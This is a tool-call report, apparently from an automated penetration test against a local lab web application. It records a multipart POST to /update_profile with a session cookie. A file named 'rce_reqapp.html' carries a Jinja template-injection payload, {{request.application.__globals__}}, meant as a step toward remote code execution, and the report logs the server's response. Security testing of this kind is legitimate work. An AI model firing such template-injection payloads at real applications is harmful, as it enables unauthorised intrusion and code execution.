# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Call ID**: 3EL9p6U8JxYh9HN9dNcFtBw6jKa

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: |-
    ------ReqAppBoundary
    Content-Disposition: form-data; name="name"

    John
    ------ReqAppBoundary
    Content-Disposition: form-data; name="lastname"

    Doe
    ------ReqAppBoundary
    Content-Disposition: form-data; name="email"

    john@example.com
    ------ReqAppBoundary
    Content-Disposition: form-data; name="loan_amount"

    10000.0
    ------ReqAppBoundary
    Content-Disposition: form-data; name="loan_term_months"

    60
    ------ReqAppBoundary
    Content-Disposition: form-data; name="monthly_payment"

    212.47
    ------ReqAppBoundary
    Content-Disposition: form-data; name="image_profile"; filename="rce_reqapp.html"
    Content-Type: text/html

    {{request.application.__globals__}}
    ------ReqAppBoundary--
content-type: multipart/form-data; boundary=----ReqAppBoundary
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4'
https: auto
keyword: success
method: POST
redirect-times: 3
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32788/update_profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32788/update_profile)
[info] request packet (1032 bytes):
POST /update_profile HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: multipart/form-data; boundary=----ReqAppBoundary
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4
Content-Length: 691

------ReqAppBoundary
Content-Disposition: form-data; name="name"

John
------ReqAppBoundary
Content-Disposition: form-data; name="lastname"

Doe
------ReqAppBoundary
Content-Disposition: form-data; name="email"

john@example.com
------ReqAppBoundary
Content-Disposition: form-data; name="loan_amount"

10000.0
------ReqAppBoundary
Content-Disposition: form-data; name="loan_term_months"

60
------ReqAppBoundary
Content-Disposition: form-data; name="monthly_payment"

212.47
------ReqAppBoundary
Content-Disposition: form-data; name="image_profile"; filename="rce_reqapp.html"
Content-Type: text/html

{{request.application.__globals__}}
------ReqAppBoundary--

[info] remote 127.0.0.1:32788 is open
[info] dns: 170ns, connect: 293.284µs, server: 14.515373ms, total: 15.829611ms
[info] response: HTTP/1.1 200 OK (body size: 5246)
[info] request packet [size:1032] saved to /home/djx/yakit-projects/temp/http-request-3870050342.txt
[info] response packet [size:5490] saved to /home/djx/yakit-projects/temp/http-response-3661209527.txt
[info] response packet too large (5490 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: success
``````````

## STDERR

(empty)
